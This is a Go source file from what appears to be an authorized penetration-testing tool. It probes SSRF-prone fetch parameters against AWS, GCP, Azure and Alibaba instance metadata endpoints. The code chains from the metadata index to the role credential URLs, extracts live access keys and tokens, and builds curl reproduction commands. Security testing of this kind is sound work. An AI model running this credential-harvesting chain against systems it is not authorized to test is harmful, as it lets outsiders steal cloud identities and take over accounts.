// Package cloudmeta proves the SSRF-to-cloud-instance-metadata class: it takes
// an authorized URL that carries a SERVER-SIDE FETCH parameter and aims that
// parameter at each major provider's link-local instance metadata service
// (AWS/Alibaba 169.254.169.254, GCP metadata.google.internal, Azure's
// /metadata/instance). It reports only when the response the TARGET returned
// carries a recognizable metadata document — the metadata index, or, worse, a
// live role credential document.
//
// Why this is a separate adapter from the generic injection testers: reaching
// instance metadata is a reachability question, not a payload question. The
// parameter is usually a perfectly legitimate feature (fetch a feed, proxy an
// image, import a URL); what makes it critical is WHERE it can be pointed. So
// the adapter is driven by a DISCOVERED parameter (webcrawl emits the endpoint,
// the engine dispatches this tool at it) and falls back to the conventional
// fetch-parameter names when the caller does not name one.
//
// Discipline:
//   - Every finding is directly observed in a response this tool received, so
//     Validated is true and the raw body is quoted as evidence.
//   - A control probe aimed at an unroutable host establishes the baseline. A
//     target that answers every fetch with the same static page never produces
//     a finding, which is what keeps a catch-all 200 out of the report.
//   - "This endpoint had no fetch parameter" is a statement about the
//     invocation, not the target: it goes to res.Output and emits no finding.
//   - Read-only. The tool only ever issues GETs through the target's own
//     feature; nothing is written anywhere.
package cloudmeta

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"sort"
	"strings"
	"time"

	"github.com/dukotah/tyto/internal/action"
	"github.com/dukotah/tyto/internal/state"
)

// maxBody bounds how much of a proxied response we read; metadata documents are
// tiny and an unbounded read is a memory hazard on a hostile target.
const maxBody = 64 << 10

// evidenceLimit bounds the quoted evidence so one finding cannot carry a whole
// page into the report.
const evidenceLimit = 2048

// controlDest is an unroutable destination used to learn what the target answers
// for a fetch that cannot succeed. Comparing against it is what distinguishes a
// real metadata response from a static catch-all page.
const controlDest = "http://tyto-control.invalid/"

// maxParams bounds how many candidate parameters we probe per invocation. The
// adapter is dispatched at every discovered endpoint, so the per-endpoint
// request budget is the thing that decides whether a full run stays affordable.
const maxParams = 3

// maxRoles bounds the credential chain: an instance may expose several roles,
// but enumerating all of them adds nothing to the proof.
const maxRoles = 3

// provider is one cloud metadata service: how to reach its index, how to reach
// its credentials, and how its documents are recognized.
type provider struct {
	name string
	// index is a URL whose body is the metadata listing/root document.
	index string
	// credsList is the URL that lists the instance's role names (AWS-style
	// providers); empty where credentials are reached in one hop.
	credsList string
	// credsDirect is a single-hop credential URL (GCP/Azure token endpoints).
	credsDirect string
	// hdrs are request headers the metadata service requires. They are sent on
	// our own request to the TARGET, so they only matter for a target that
	// forwards headers; recorded here because a finding should say what was
	// needed.
	hdrs map[string]string
}

// providers is the probe set, in the order a finding is most likely.
var providers = []provider{
	{
		name:      "AWS EC2 IMDSv1",
		index:     "http://169.254.169.254/latest/meta-data/",
		credsList: "http://169.254.169.254/latest/meta-data/iam/security-credentials",
	},
	{
		name:        "GCP compute metadata",
		index:       "http://metadata.google.internal/computeMetadata/v1/instance/",
		credsDirect: "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
		hdrs:        map[string]string{"Metadata-Flavor": "Google"},
	},
	{
		name:        "Azure IMDS",
		index:       "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
		credsDirect: "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
		hdrs:        map[string]string{"Metadata": "true"},
	},
	{
		name:      "Alibaba Cloud metadata",
		index:     "http://100.100.100.200/latest/meta-data/",
		credsList: "http://100.100.100.200/latest/meta-data/ram/security-credentials",
	},
}

// fetchParams are the conventional names of a parameter that makes the SERVER
// perform a request. They are the default candidate set when the caller does not
// name a parameter and no parameter value looks like a URL.
var fetchParams = map[string]bool{
	"url": true, "uri": true, "u": true, "link": true, "src": true, "source": true,
	"dest": true, "destination": true, "target": true, "path": true, "page": true,
	"feed": true, "rss": true, "image": true, "img": true, "load": true, "fetch": true,
	"proxy": true, "remote": true, "request": true, "callback": true, "webhook": true,
	"document": true, "doc": true, "file": true, "domain": true, "host": true,
	"import": true, "preview": true, "render": true, "upstream": true,
}

// blindParams are the names we append when the target URL carries no query at
// all: the handful that are worth one speculative probe each.
var blindParams = []string{"url", "uri", "target", "dest"}

type Tool struct{ http *http.Client }

func New() *Tool {
	return &Tool{http: &http.Client{
		Timeout: 10 * time.Second,
		// Do not follow redirects: a 302 to the metadata service is the target's
		// answer, and following it would make OUR host the one that fetched it.
		CheckRedirect: func(*http.Request, []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}}
}

func (t *Tool) Name() string { return "cloudmeta" }

// Category is scan: this enumerates where an existing feature can be pointed. It
// sends no payload to an interpreter and alters no state.
func (t *Tool) Category() action.Category { return action.CategoryScan }

// MaxRisk is medium: the probe makes the TARGET issue a request to an internal
// address. That is active, more than a banner grab, and well short of
// exploitation.
func (t *Tool) MaxRisk() action.RiskLevel { return action.RiskMedium }

func (t *Tool) Execute(ctx context.Context, a action.Action) (action.Result, error) {
	res := action.Result{ActionID: a.ID, Tool: t.Name(), StartedAt: time.Now().UTC()}

	base, err := url.Parse(normalizeURL(a.Target))
	if err != nil {
		res.Err = err.Error()
		res.FinishedAt = time.Now().UTC()
		return res, err
	}

	cands, blind := candidateParams(base, a.Params)
	if len(cands) == 0 {
		// A statement about the invocation, never a finding.
		res.Success = true
		res.Output = fmt.Sprintf("%s: no server-side-fetch parameter to aim at instance metadata", base)
		res.FinishedAt = time.Now().UTC()
		return res, nil
	}

	var (
		findings []state.Finding
		creds    []state.Credential
		probes   int
		reached  []string
	)

	for _, p := range cands {
		if len(findings) > 0 {
			// One proven parameter is the finding. A second one on the same
			// endpoint is the same finding with a different parameter name in
			// it, and this adapter runs against every discovered endpoint, so
			// the request budget is better spent elsewhere.
			break
		}
		control, controlOK := t.probe(ctx, base, p, controlDest, nil, a.Cookie)
		probes++

		for _, prov := range providers {
			idx, ok := t.probe(ctx, base, p, prov.index, prov.hdrs, a.Cookie)
			probes++
			if !ok || sameAsControl(idx, control, controlOK) {
				continue
			}
			if !looksLikeMetadataIndex(prov.name, idx.body) {
				continue
			}
			reached = append(reached, fmt.Sprintf("%s via %s", prov.name, p))

			// The index is reachable, so go one step further and try to pull an
			// actual credential document — the difference between "an internal
			// address is reachable" and "here are the instance's keys".
			gotCreds := false
			for _, cu := range t.credentialURLs(ctx, base, p, prov, a.Cookie, &probes) {
				cr, ok := t.probe(ctx, base, p, cu, prov.hdrs, a.Cookie)
				probes++
				if !ok || sameAsControl(cr, control, controlOK) {
					continue
				}
				key, secret, isCred := parseCredentialDoc(cr.body)
				if !isCred {
					continue
				}
				gotCreds = true
				findings = append(findings, state.Finding{
					ID:       fmt.Sprintf("CLOUDMETA-%s-%d", a.ID, len(findings)),
					Title:    "SSRF reaches cloud instance metadata and returns live role credentials",
					Severity: state.SeverityCritical,
					Target:   base.String(),
					Param:    p,
					Description: fmt.Sprintf("The %q parameter is a server-side fetch: the application retrieves whatever URL it is given and returns the body. "+
						"Pointing it at the %s endpoint %s returned the instance's role credential document, so an unauthenticated caller can read the credentials "+
						"the host itself runs as. These are not credentials the application was ever meant to hand out.",
						p, prov.name, cu),
					Evidence: fmt.Sprintf("GET %s\n--- response (%d) ---\n%s",
						probeURL(base, p, cu), cr.status, truncate(cr.body, evidenceLimit)),
					Repro: fmt.Sprintf("curl -s %q", probeURL(base, p, cu)),
					Impact: "The credentials returned are the identity the instance runs as. Anything that identity is permitted to do in the cloud account " +
						"can be done from outside, with no further access to the host: read object storage, read secrets, enumerate the account. " +
						"Combined with an over-broad role this is a full account compromise, and it is reachable from one GET.",
					Tool:      t.Name(),
					Validated: true,
				})
				if key != "" && secret != "" {
					creds = append(creds, state.Credential{
						ID:       fmt.Sprintf("CLOUDMETA-CRED-%s-%d", a.ID, len(creds)),
						Kind:     state.CredKey,
						Username: key,
						Secret:   secret,
						Source:   t.Name() + " " + probeURL(base, p, cu),
						Target:   base.Host,
						FoundAt:  time.Now().UTC(),
					})
				}
			}

			if !gotCreds {
				findings = append(findings, state.Finding{
					ID:       fmt.Sprintf("CLOUDMETA-%s-%d", a.ID, len(findings)),
					Title:    "SSRF reaches the cloud instance metadata service",
					Severity: state.SeverityHigh,
					Target:   base.String(),
					Param:    p,
					Description: fmt.Sprintf("The %q parameter is a server-side fetch and can be aimed at the link-local instance metadata address. "+
						"Requesting %s returned the %s metadata index, so the parameter reaches an internal address that is never meant to be reachable "+
						"from outside the instance. No credential document came back on this probe, which does not mean one is unreachable.",
						p, prov.index, prov.name),
					Evidence: fmt.Sprintf("GET %s\n--- response (%d) ---\n%s",
						probeURL(base, p, prov.index), idx.status, truncate(idx.body, evidenceLimit)),
					Repro: fmt.Sprintf("curl -s %q", probeURL(base, p, prov.index)),
					Impact: "A server-side request that reaches link-local metadata is the standard path from an external SSRF to cloud credentials. " +
						"The same parameter also reaches every other internal address the instance can route to.",
					Tool:      t.Name(),
					Validated: true,
				})
			}
			// One provider per parameter is proof enough; a second would be the
			// same finding with a different hostname in it.
			break
		}
	}

	res.Findings = findings
	res.Credentials = creds
	res.Success = true
	mode := "discovered"
	if blind {
		mode = "speculative"
	}
	if len(reached) > 0 {
		res.Output = fmt.Sprintf("%s: %d %s parameter(s), %d probe(s), metadata reached: %s",
			base, len(cands), mode, probes, strings.Join(reached, ", "))
	} else {
		res.Output = fmt.Sprintf("%s: %d %s parameter(s), %d probe(s), no metadata service reachable",
			base, len(cands), mode, probes)
	}
	res.FinishedAt = time.Now().UTC()
	return res, nil
}

// candidateParams decides which parameters to aim. Precedence: an explicitly
// named parameter, then parameters on the target whose value is already an
// absolute URL (the strongest signal that the server fetches it), then the
// conventional fetch-parameter names present on the target, then every parameter
// the target carries, and finally — for a target with no query at all — a short
// speculative list. blind reports whether the parameters were invented rather
// than observed.
func candidateParams(base *url.URL, params map[string]string) (names []string, blind bool) {
	if p := firstNonEmpty(params, "param", "parameter", "fetch_param"); p != "" {
		return []string{p}, false
	}
	q := base.Query()
	var urlValued, conventional, all []string
	for n, vs := range q {
		all = append(all, n)
		if fetchParams[strings.ToLower(n)] {
			conventional = append(conventional, n)
		}
		for _, v := range vs {
			if strings.Contains(v, "://") {
				urlValued = append(urlValued, n)
				break
			}
		}
	}
	for _, set := range [][]string{urlValued, conventional, all} {
		if len(set) > 0 {
			sort.Strings(set)
			return clamp(dedup(set), maxParams), false
		}
	}
	return blindParams, true
}

// credentialURLs returns the credential documents to try for a provider. For the
// AWS-style providers it first asks the metadata service for the role names, so
// the chain follows the service's own answer instead of guessing a role.
func (t *Tool) credentialURLs(ctx context.Context, base *url.URL, param string, prov provider, cookie string, probes *int) []string {
	if prov.credsDirect != "" {
		return []string{prov.credsDirect}
	}
	if prov.credsList == "" {
		return nil
	}
	list, ok := t.probe(ctx, base, param, prov.credsList, prov.hdrs, cookie)
	*probes++
	if !ok {
		return nil
	}
	var out []string
	for _, role := range roleNames(list.body) {
		out = append(out, strings.TrimSuffix(prov.credsList, "/")+"/"+role)
		if len(out) >= maxRoles {
			break
		}
	}
	return out
}

// roleNames reads role names out of an IMDS security-credentials listing: one
// bare name per line. Anything that cannot be a role name (whitespace, markup,
// absurd length) is dropped, so an HTML error page yields nothing.
func roleNames(body string) []string {
	var out []string
	for _, line := range strings.Split(body, "\n") {
		n := strings.TrimSpace(line)
		if n == "" || len(n) > 128 {
			continue
		}
		if strings.ContainsAny(n, " \t<>{}\"'") {
			continue
		}
		out = append(out, strings.TrimSuffix(n, "/"))
	}
	return out
}

// indexMarkers are the tokens that identify a provider's metadata index. Two
// distinct markers must be present: one alone ("hostname") is a word that
// appears on ordinary pages, two together are not.
var indexMarkers = map[string][]string{
	"AWS EC2 IMDSv1": {
		"ami-id", "instance-id", "instance-type", "local-hostname", "local-ipv4",
		"placement", "security-credentials", "public-keys", "reservation-id",
		"iam/", "hostname", "block-device-mapping", "network/",
	},
	"Alibaba Cloud metadata": {
		"instance-id", "image-id", "hostname", "zone-id", "region-id",
		"ram/", "security-credentials", "private-ipv4", "network/",
	},
	"GCP compute metadata": {
		"service-accounts/", "machine-type", "hostname", "zone",
		"attributes/", "network-interfaces/", "numeric-project-id", "scheduling/",
	},
	"Azure IMDS": {
		"vmid", "subscriptionid", "resourcegroupname", "ostype",
		"vmsize", "privateipaddress", "azenvironment", "\"compute\"",
	},
}

// looksLikeMetadataIndex is the positive test for a metadata index document. It
// is deliberately conservative: a detector that fires on anything is worse than
// no detector, and the benchmark carries a false-positive corpus.
func looksLikeMetadataIndex(providerName, body string) bool {
	if strings.TrimSpace(body) == "" {
		return false
	}
	low := strings.ToLower(body)
	// An HTML document is the application talking, not a metadata service.
	if strings.Contains(low, "<html") || strings.Contains(low, "<!doctype html") {
		return false
	}
	hits := 0
	for _, m := range indexMarkers[providerName] {
		if strings.Contains(low, m) {
			hits++
		}
	}
	return hits >= 2
}

// parseCredentialDoc recognizes a credential document from any of the providers
// and, where it can, extracts the key id and secret for the operator's report.
// It requires at least two co-occurring credential fields, so a page that merely
// mentions "token" is not a credential.
func parseCredentialDoc(body string) (keyID, secret string, ok bool) {
	low := strings.ToLower(body)
	if strings.Contains(low, "<html") || strings.Contains(low, "<!doctype html") {
		return "", "", false
	}
	// AWS / Alibaba shape: an access key plus its secret (and usually a session
	// token). Nothing else serves these two field names together.
	hasKey := strings.Contains(low, "accesskeyid")
	hasSecret := strings.Contains(low, "secretaccesskey")
	if hasKey && hasSecret {
		return jsonString(body, "AccessKeyId"), jsonString(body, "SecretAccessKey"), true
	}
	// GCP / Azure shape: an OAuth access token issued to the instance identity.
	if strings.Contains(low, "access_token") &&
		(strings.Contains(low, "token_type") || strings.Contains(low, "expires_in") ||
			strings.Contains(low, "expires_on") || strings.Contains(low, "client_id")) {
		return "instance-identity", jsonString(body, "access_token"), true
	}
	return "", "", false
}

// jsonString pulls one string value out of a flat JSON document without
// unmarshalling into a provider-specific struct (the documents differ per
// provider and per API version). It returns "" when the key is absent.
func jsonString(body, key string) string {
	i := strings.Index(body, `"`+key+`"`)
	if i < 0 {
		return ""
	}
	rest := body[i+len(key)+2:]
	c := strings.IndexByte(rest, ':')
	if c < 0 {
		return ""
	}
	rest = strings.TrimLeft(rest[c+1:], " \t\r\n")
	if len(rest) == 0 || rest[0] != '"' {
		return ""
	}
	rest = rest[1:]
	e := strings.IndexByte(rest, '"')
	if e < 0 {
		return ""
	}
	return rest[:e]
}

// response is one proxied answer.
type response struct {
	status int
	body   string
}

// sameAsControl reports whether a probe's answer is indistinguishable from the
// answer a deliberately-unroutable destination produced. A target that serves
// one static page for every fetch therefore produces no finding.
func sameAsControl(r, control response, controlOK bool) bool {
	return controlOK && r.status == control.status && r.body == control.body
}

// probeURL builds the URL we send to the TARGET: its own query, with the one
// parameter replaced by the destination we want the server to fetch.
func probeURL(base *url.URL, param, dest string) string {
	u := *base
	q := u.Query()
	q.Set(param, dest)
	u.RawQuery = q.Encode()
	return u.String()
}

func (t *Tool) probe(ctx context.Context, base *url.URL, param, dest string, hdrs map[string]string, cookie string) (response, bool) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, probeURL(base, param, dest), nil)
	if err != nil {
		return response{}, false
	}
	req.Header.Set("User-Agent", "tyto-cloudmeta")
	for k, v := range hdrs {
		req.Header.Set(k, v)
	}
	if cookie != "" {
		req.Header.Set("Cookie", cookie)
	}
	resp, err := t.http.Do(req)
	if err != nil {
		return response{}, false
	}
	defer resp.Body.Close()
	b, err := io.ReadAll(io.LimitReader(resp.Body, maxBody))
	if err != nil {
		return response{}, false
	}
	return response{status: resp.StatusCode, body: string(b)}, true
}

func firstNonEmpty(params map[string]string, keys ...string) string {
	for _, k := range keys {
		if v := strings.TrimSpace(params[k]); v != "" {
			return v
		}
	}
	return ""
}

func dedup(in []string) []string {
	seen := map[string]bool{}
	out := make([]string, 0, len(in))
	for _, s := range in {
		if seen[s] {
			continue
		}
		seen[s] = true
		out = append(out, s)
	}
	return out
}

func clamp(in []string, n int) []string {
	if len(in) > n {
		return in[:n]
	}
	return in
}

func truncate(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "\n... [truncated]"
}

func normalizeURL(target string) string {
	if strings.Contains(target, "://") {
		return target
	}
	if strings.HasSuffix(target, ":443") || strings.HasSuffix(target, ":8443") {
		return "https://" + target
	}
	return "http://" + target
}
